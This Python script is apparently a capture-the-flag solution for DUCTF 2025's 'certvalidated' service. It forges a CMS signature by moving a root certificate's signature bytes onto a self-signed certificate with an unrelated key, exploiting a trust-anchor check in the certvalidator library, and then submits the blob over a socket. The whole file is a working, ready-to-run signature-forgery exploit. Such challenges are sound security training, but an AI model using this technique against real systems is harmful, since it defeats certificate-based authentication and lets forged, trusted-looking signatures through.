#!/usr/bin/env python3
"""Forge a CMS signature accepted by DUCTF 2025's certvalidated service."""

import argparse
import base64
import datetime as dt
import socket

from asn1crypto import cms
from asn1crypto import x509 as asn1_x509
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding, rsa
from cryptography.x509.oid import NameOID


MESSAGE = b"just a random hex string: af17a1f2654d3d40f532e314c7347cfaf24af12be4b43c5fc95f9fb98ce74601"


def make_attacker_certificate(root_pem: bytes) -> tuple[bytes, rsa.RSAPrivateKey]:
    """Make a self-signed leaf, then transplant the root's signature BIT STRING.

    The private key below signs the CMS message.  It is deliberately unrelated to
    the public key in root.crt; certvalidator incorrectly uses only the copied
    outer certificate signature to decide that this certificate is a trust anchor.
    """
    root = x509.load_pem_x509_certificate(root_pem)
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    subject = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "not-ductf")])
    now = dt.datetime.now(dt.timezone.utc)

    cert = (
        x509.CertificateBuilder()
        .subject_name(subject)
        # Matching the root's subject here makes issuer-based CMS lookup simple.
        .issuer_name(root.subject)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - dt.timedelta(minutes=1))
        .not_valid_after(now + dt.timedelta(days=1))
        .add_extension(
            x509.KeyUsage(
                digital_signature=True,
                content_commitment=False,
                key_encipherment=False,
                data_encipherment=False,
                key_agreement=False,
                key_cert_sign=False,
                crl_sign=False,
                encipher_only=False,
                decipher_only=False,
            ),
            critical=True,
        )
        # We need a syntactically valid certificate, not a root-signed one.
        .sign(key, hashes.SHA256())
    )

    attacker_asn1 = asn1_x509.Certificate.load(cert.public_bytes(serialization.Encoding.DER))
    root_asn1 = asn1_x509.Certificate.load(root.public_bytes(serialization.Encoding.DER))
    attacker_asn1["signature_value"] = root_asn1["signature_value"]
    return attacker_asn1.dump(), key


def make_cms(root_pem: bytes) -> bytes:
    forged_der, key = make_attacker_certificate(root_pem)
    forged = asn1_x509.Certificate.load(forged_der)
    message_signature = key.sign(MESSAGE, padding.PKCS1v15(), hashes.SHA256())

    signed_data = cms.SignedData(
        {
            "version": "v1",
            "digest_algorithms": [{"algorithm": "sha256"}],
            "encap_content_info": {"content_type": "data", "content": MESSAGE},
            "certificates": [cms.CertificateChoices.load(forged_der)],
            "signer_infos": [
                {
                    "version": "v1",
                    "sid": cms.IssuerAndSerialNumber(
                        {
                            "issuer": forged.issuer,
                            "serial_number": forged.serial_number,
                        }
                    ),
                    "digest_algorithm": {"algorithm": "sha256"},
                    "signature_algorithm": {"algorithm": "sha256_rsa"},
                    "signature": message_signature,
                }
            ],
        }
    )
    return cms.ContentInfo({"content_type": "signed_data", "content": signed_data}).dump()


def recv_until(sock: socket.socket, marker: bytes) -> bytes:
    received = b""
    while marker not in received:
        block = sock.recv(4096)
        if not block:
            break
        received += block
    return received


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("host", nargs="?", default="127.0.0.1")
    parser.add_argument("port", nargs="?", type=int, default=31338)
    parser.add_argument("--root", default="root.crt", help="path to the supplied root certificate")
    args = parser.parse_args()

    blob = base64.b64encode(make_cms(open(args.root, "rb").read()))
    with socket.create_connection((args.host, args.port), timeout=10) as sock:
        banner = recv_until(sock, b"Your CMS blob (base64): ")
        if b"Sign this! <<" not in banner:
            raise RuntimeError(f"unexpected server banner: {banner!r}")
        sock.sendall(blob + b"\n")
        print(sock.recv(4096).decode(errors="replace"), end="")


if __name__ == "__main__":
    main()
